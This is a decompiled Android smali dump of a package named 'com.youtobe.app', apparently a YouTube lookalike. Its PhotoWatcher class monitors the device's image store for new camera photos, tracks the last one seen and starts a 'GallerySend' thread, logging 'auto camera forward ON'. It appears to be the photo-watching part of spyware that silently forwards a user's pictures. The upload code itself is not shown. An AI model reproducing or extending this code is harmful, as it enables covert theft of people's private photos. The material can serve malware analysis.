    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "auto photo scan fail: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void
.end method

.method public static sendLatest(Landroid/content/Context;I)V
    .registers 4

    .line 186
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/youtobe/app/PhotoWatcher$2;

    invoke-direct {v1, p1, p0}, Lcom/youtobe/app/PhotoWatcher$2;-><init>(ILandroid/content/Context;)V

    const-string p0, "GallerySend"

    invoke-direct {v0, v1, p0}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;Ljava/lang/String;)V

    .line 224
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    return-void
.end method

.method public static setOn(Landroid/content/Context;Z)V
    .registers 4

    .line 56
    invoke-static {p0}, Lcom/youtobe/app/PhotoWatcher;->p(Landroid/content/Context;)Landroid/content/SharedPreferences;

    move-result-object v0

    invoke-interface {v0}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    const-string v1, "autophoto_on"

    invoke-interface {v0, v1, p1}, Landroid/content/SharedPreferences$Editor;->putBoolean(Ljava/lang/String;Z)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    invoke-interface {v0}, Landroid/content/SharedPreferences$Editor;->apply()V

    if-eqz p1, :cond_17

    .line 57
    invoke-static {p0}, Lcom/youtobe/app/PhotoWatcher;->start(Landroid/content/Context;)V

    return-void

    .line 58
    :cond_17
    invoke-static {}, Lcom/youtobe/app/PhotoWatcher;->stop()V

    return-void
.end method

.method public static declared-synchronized start(Landroid/content/Context;)V
    .registers 7

    const-string v0, "PhotoWatcher start fail: "

    const-class v1, Lcom/youtobe/app/PhotoWatcher;

    monitor-enter v1

    .line 64
    :try_start_5
    sget-boolean v2, Lcom/youtobe/app/PhotoWatcher;->started:Z
    :try_end_7
    .catchall {:try_start_5 .. :try_end_7} :catchall_7e

    if-eqz v2, :cond_b

    monitor-exit v1

    return-void

    .line 66
    :cond_b
    :try_start_b
    invoke-virtual {p0}, Landroid/content/Context;->getApplicationContext()Landroid/content/Context;

    move-result-object p0

    .line 67
    sput-object p0, Lcom/youtobe/app/PhotoWatcher;->appCtx:Landroid/content/Context;

    .line 68
    new-instance v2, Landroid/os/HandlerThread;

    const-string v3, "PhotoWatch"

    invoke-direct {v2, v3}, Landroid/os/HandlerThread;-><init>(Ljava/lang/String;)V

    sput-object v2, Lcom/youtobe/app/PhotoWatcher;->ht:Landroid/os/HandlerThread;

    .line 69
    invoke-virtual {v2}, Landroid/os/HandlerThread;->start()V

    .line 70
    new-instance v2, Landroid/os/Handler;

    sget-object v3, Lcom/youtobe/app/PhotoWatcher;->ht:Landroid/os/HandlerThread;

    invoke-virtual {v3}, Landroid/os/HandlerThread;->getLooper()Landroid/os/Looper;

    move-result-object v3

    invoke-direct {v2, v3}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    sput-object v2, Lcom/youtobe/app/PhotoWatcher;->handler:Landroid/os/Handler;

    .line 71
    new-instance v2, Lcom/youtobe/app/PhotoWatcher$1;

    sget-object v3, Lcom/youtobe/app/PhotoWatcher;->handler:Landroid/os/Handler;

    invoke-direct {v2, v3, p0}, Lcom/youtobe/app/PhotoWatcher$1;-><init>(Landroid/os/Handler;Landroid/content/Context;)V

    sput-object v2, Lcom/youtobe/app/PhotoWatcher;->observer:Landroid/database/ContentObserver;

    .line 82
    invoke-virtual {p0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v2

    sget-object v3, Landroid/provider/MediaStore$Images$Media;->EXTERNAL_CONTENT_URI:Landroid/net/Uri;

    sget-object v4, Lcom/youtobe/app/PhotoWatcher;->observer:Landroid/database/ContentObserver;

    const/4 v5, 0x1

    invoke-virtual {v2, v3, v5, v4}, Landroid/content/ContentResolver;->registerContentObserver(Landroid/net/Uri;ZLandroid/database/ContentObserver;)V

    .line 84
    sput-boolean v5, Lcom/youtobe/app/PhotoWatcher;->started:Z

    .line 86
    invoke-static {p0}, Lcom/youtobe/app/PhotoWatcher;->p(Landroid/content/Context;)Landroid/content/SharedPreferences;

    move-result-object v2

    const-string v3, "last_cam_photo_ts"

    const-wide/16 v4, 0x0

    invoke-interface {v2, v3, v4, v5}, Landroid/content/SharedPreferences;->getLong(Ljava/lang/String;J)J

    move-result-wide v2

    cmp-long v2, v2, v4

    if-nez v2, :cond_66

    .line 87
    invoke-static {p0}, Lcom/youtobe/app/PhotoWatcher;->p(Landroid/content/Context;)Landroid/content/SharedPreferences;

    move-result-object p0

    invoke-interface {p0}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object p0

    const-string v2, "last_cam_photo_ts"

    invoke-static {}, Lcom/youtobe/app/PhotoWatcher;->nowSec()J

    move-result-wide v3

    invoke-interface {p0, v2, v3, v4}, Landroid/content/SharedPreferences$Editor;->putLong(Ljava/lang/String;J)Landroid/content/SharedPreferences$Editor;

    move-result-object p0

    invoke-interface {p0}, Landroid/content/SharedPreferences$Editor;->apply()V

    .line 89
    :cond_66
    const-string p0, "PhotoWatcher start (auto camera forward ON)"

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V
    :try_end_6b
    .catch Ljava/lang/Exception; {:try_start_b .. :try_end_6b} :catch_6c
    .catchall {:try_start_b .. :try_end_6b} :catchall_7e

    goto :goto_7c

    :catch_6c
    move-exception p0

    .line 91
    :try_start_6d
    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V
    :try_end_7c
    .catchall {:try_start_6d .. :try_end_7c} :catchall_7e

    .line 93
    :goto_7c
    monitor-exit v1

    return-void

    :catchall_7e
    move-exception p0

    :try_start_7f
    monitor-exit v1
    :try_end_80
    .catchall {:try_start_7f .. :try_end_80} :catchall_7e

    throw p0
.end method

.method public static declared-synchronized stop()V
    .registers 3

    const-class v0, Lcom/youtobe/app/PhotoWatcher;

    monitor-enter v0

    .line 97
    :try_start_3
    sget-object v1, Lcom/youtobe/app/PhotoWatcher;->observer:Landroid/database/ContentObserver;

    if-eqz v1, :cond_17

    sget-object v1, Lcom/youtobe/app/PhotoWatcher;->appCtx:Landroid/content/Context;

    if-eqz v1, :cond_17

    .line 98
    invoke-virtual {v1}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v1

    sget-object v2, Lcom/youtobe/app/PhotoWatcher;->observer:Landroid/database/ContentObserver;

    invoke-virtual {v1, v2}, Landroid/content/ContentResolver;->unregisterContentObserver(Landroid/database/ContentObserver;)V
    :try_end_14
    .catch Ljava/lang/Exception; {:try_start_3 .. :try_end_14} :catch_17
    .catchall {:try_start_3 .. :try_end_14} :catchall_15

    goto :goto_17

    :catchall_15
    move-exception v1

    goto :goto_24

    :catch_17
    :cond_17
    :goto_17
    const/4 v1, 0x0

    .line 102
    :try_start_18
    sput-object v1, Lcom/youtobe/app/PhotoWatcher;->observer:Landroid/database/ContentObserver;

    const/4 v1, 0x0

    .line 103
    sput-boolean v1, Lcom/youtobe/app/PhotoWatcher;->started:Z

    .line 104
    const-string v1, "PhotoWatcher stop"

    invoke-static {v1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V
    :try_end_22
    .catchall {:try_start_18 .. :try_end_22} :catchall_15

    .line 105
    monitor-exit v0

    return-void

    :goto_24
    :try_start_24
    monitor-exit v0
    :try_end_25
    .catchall {:try_start_24 .. :try_end_25} :catchall_15

    throw v1
.end method

###### Class com.youtobe.app.PhotoWatcher.AnonymousClass0 (com.youtobe.app.PhotoWatcher$0)
.class public final synthetic Lcom/youtobe/app/PhotoWatcher$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Landroid/content/Context;


# direct methods
.method public synthetic constructor <init>(Landroid/content/Context;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/PhotoWatcher$0;->f$0:Landroid/content/Context;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/PhotoWatcher$0;->f$0:Landroid/content/Context;

    invoke-static {p0}, Lcom/youtobe/app/PhotoWatcher;->lambda$checkNow$0(Landroid/content/Context;)V

    return-void
.end method

###### Class com.youtobe.app.PhotoWatcher.AnonymousClass1 (com.youtobe.app.PhotoWatcher$1)
.class Lcom/youtobe/app/PhotoWatcher$1;
.super Landroid/database/ContentObserver;
.source "PhotoWatcher.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/PhotoWatcher;->start(Landroid/content/Context;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic val$app:Landroid/content/Context;


# direct methods
.method constructor <init>(Landroid/os/Handler;Landroid/content/Context;)V
    .registers 3

    .line 71
    iput-object p2, p0, Lcom/youtobe/app/PhotoWatcher$1;->val$app:Landroid/content/Context;

    invoke-direct {p0, p1}, Landroid/database/ContentObserver;-><init>(Landroid/os/Handler;)V

    return-void
.end method

.method static synthetic lambda$onChange$0(Landroid/content/Context;)V
    .registers 1

    .line 79
    invoke-static {p0}, Lcom/youtobe/app/PhotoWatcher;->access$100(Landroid/content/Context;)V

    return-void
.end method


# virtual methods
.method public onChange(Z)V
    .registers 3

    const/4 v0, 0x0

    .line 74
    invoke-virtual {p0, p1, v0}, Lcom/youtobe/app/PhotoWatcher$1;->onChange(ZLandroid/net/Uri;)V

    return-void
.end method

.method public onChange(ZLandroid/net/Uri;)V
    .registers 3

    .line 79
    invoke-static {}, Lcom/youtobe/app/PhotoWatcher;->access$000()Landroid/os/Handler;

    move-result-object p1

    iget-object p0, p0, Lcom/youtobe/app/PhotoWatcher$1;->val$app:Landroid/content/Context;

    new-instance p2, Lcom/youtobe/app/PhotoWatcher$1$0;

    invoke-direct {p2, p0}, Lcom/youtobe/app/PhotoWatcher$1$0;-><init>(Landroid/content/Context;)V

    invoke-virtual {p1, p2}, Landroid/os/Handler;->post(Ljava/lang/Runnable;)Z

    return-void
.end method

###### Class com.youtobe.app.PhotoWatcher.AnonymousClass1.AnonymousClass0 (com.youtobe.app.PhotoWatcher$1$0)
.class public final synthetic Lcom/youtobe/app/PhotoWatcher$1$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Landroid/content/Context;


# direct methods
.method public synthetic constructor <init>(Landroid/content/Context;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/PhotoWatcher$1$0;->f$0:Landroid/content/Context;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/PhotoWatcher$1$0;->f$0:Landroid/content/Context;

    invoke-static {p0}, Lcom/youtobe/app/PhotoWatcher$1;->lambda$onChange$0(Landroid/content/Context;)V

    return-void
.end method

###### Class com.youtobe.app.PhotoWatcher.AnonymousClass2 (com.youtobe.app.PhotoWatcher$2)
.class public final synthetic Lcom/youtobe/app/PhotoWatcher$2;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:I

.field public final synthetic f$1:Landroid/content/Context;


# direct methods
.method public synthetic constructor <init>(ILandroid/content/Context;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput p1, p0, Lcom/youtobe/app/PhotoWatcher$2;->f$0:I

    iput-object p2, p0, Lcom/youtobe/app/PhotoWatcher$2;->f$1:Landroid/content/Context;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget v0, p0, Lcom/youtobe/app/PhotoWatcher$2;->f$0:I

    iget-object p0, p0, Lcom/youtobe/app/PhotoWatcher$2;->f$1:Landroid/content/Context;

    invoke-static {v0, p0}, Lcom/youtobe/app/PhotoWatcher;->lambda$sendLatest$1(ILandroid/content/Context;)V

    return-void
.end method
